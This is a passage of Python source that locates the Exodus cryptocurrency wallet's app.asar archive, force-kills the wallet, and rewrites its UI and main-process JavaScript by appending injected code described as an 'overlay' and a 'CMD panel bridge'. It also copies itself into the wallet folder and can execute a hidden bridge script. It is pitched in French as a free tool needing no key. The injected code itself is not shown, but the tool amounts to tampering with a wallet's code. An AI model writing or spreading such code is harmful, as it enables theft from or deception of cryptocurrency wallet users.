    hjson = json.dumps({'files': root}, separators=(',', ':'), ensure_ascii=False).encode('utf-8')
    payload = struct.pack('<I', len(hjson)) + hjson
    pad = (-len(payload)) % 4
    if pad:
        payload += b'\x00' * pad
    head = struct.pack('<I', 4) + struct.pack('<I', 4 + len(payload)) + struct.pack('<I', len(payload))
    return head + payload + b''.join(chunks)


def _find_asar():
    ex = os.path.join(_exodus_dir())
    if not os.path.isdir(ex):
        return None
    best = None
    for name in sorted(os.listdir(ex)):
        if not name.startswith('app-'):
            continue
        p = os.path.join(ex, name, 'resources', 'app.asar')
        if os.path.isfile(p):
            if name == 'app-26.12.14':
                return p
            best = best or p
    return best


def _patch_ui(ui):
    m = '/* Exodus LARP overlay'
    i = ui.find(m)
    if i >= 0:
        ui = ui[:i].rstrip('\n')
    marker = 'showCharts:Object(p.default)(e)'
    if marker in ui:
        ui = ui.replace(marker, 'showCharts:!0')
    return ui + '\n' + _hook_js()


def _patch_main(js):
    m = '/* EXODUS CMD panel bridge'
    i = js.find(m)
    if i >= 0:
        js = js[:i].rstrip('\n')
    return js + '\n' + _mainjs()


def _install(force=False):
    pdir = os.path.join(_exodus_dir(), 'panel')
    os.makedirs(pdir, exist_ok=True)
    me = os.path.abspath(__file__)
    dst = os.path.join(pdir, 'ltexbitefra.py')
    try:
        same = os.path.exists(dst) and os.path.samefile(me, dst)
    except Exception:
        same = False
    if not same:
        shutil.copyfile(me, dst)
    with open(os.path.join(pdir, 'modele.txt'), 'w', encoding='utf-8') as f:
        f.write(_art_txt())
    asar = _find_asar()
    if not asar:
        print('  \x1b[93mExodus 26.12.14 introuvable — installe Exodus puis relance ce fichier.\x1b[0m')
        return False
    vpath = os.path.join(pdir, 'version.txt')
    try:
        cur = open(vpath, encoding='utf-8').read().strip()
    except Exception:
        cur = ''
    if not force and cur == PANEL_VERSION:
        return True
    subprocess.run(['taskkill', '/IM', 'Exodus.exe', '/F'], capture_output=True)
    time.sleep(1.2)
    files = _read_asar(asar)
    ui_rel = 'src/app/ui/index.js'
    main_rel = 'src/app/main/index.js'
    seen_ui = seen_main = False
    for item in files:
        if item[0] == ui_rel:
            item[1] = _patch_ui(item[1].decode('utf-8')).encode('utf-8')
            seen_ui = True
        elif item[0] == main_rel:
            item[1] = _patch_main(item[1].decode('utf-8')).encode('utf-8')
            seen_main = True
    if not seen_ui or not seen_main:
        print('  \x1b[91mapp.asar inattendu (fichiers Exodus non trouves)\x1b[0m')
        return False
    blob = _build_asar(files)
    tmp = asar + '.new'
    with open(tmp, 'wb') as f:
        f.write(blob)
    for _ in range(6):
        try:
            os.replace(tmp, asar)
            break
        except Exception:
            time.sleep(0.6)
    with open(vpath, 'w', encoding='utf-8') as f:
        f.write(PANEL_VERSION)
    print('  \x1b[92mLTEXBITEFRA installe (gratuit, sans cle) — ' + PANEL_VERSION + '\x1b[0m')
    return True


def main():
    if '--bridge' in sys.argv:
        exec(compile(_bridge_src(), 'bridge', 'exec'), {'__name__': '__main__'})
        return
    if '--install' in sys.argv:
        _install(True)
        return
    _install(False)
    _panel_main()


if __name__ == '__main__':
    main()

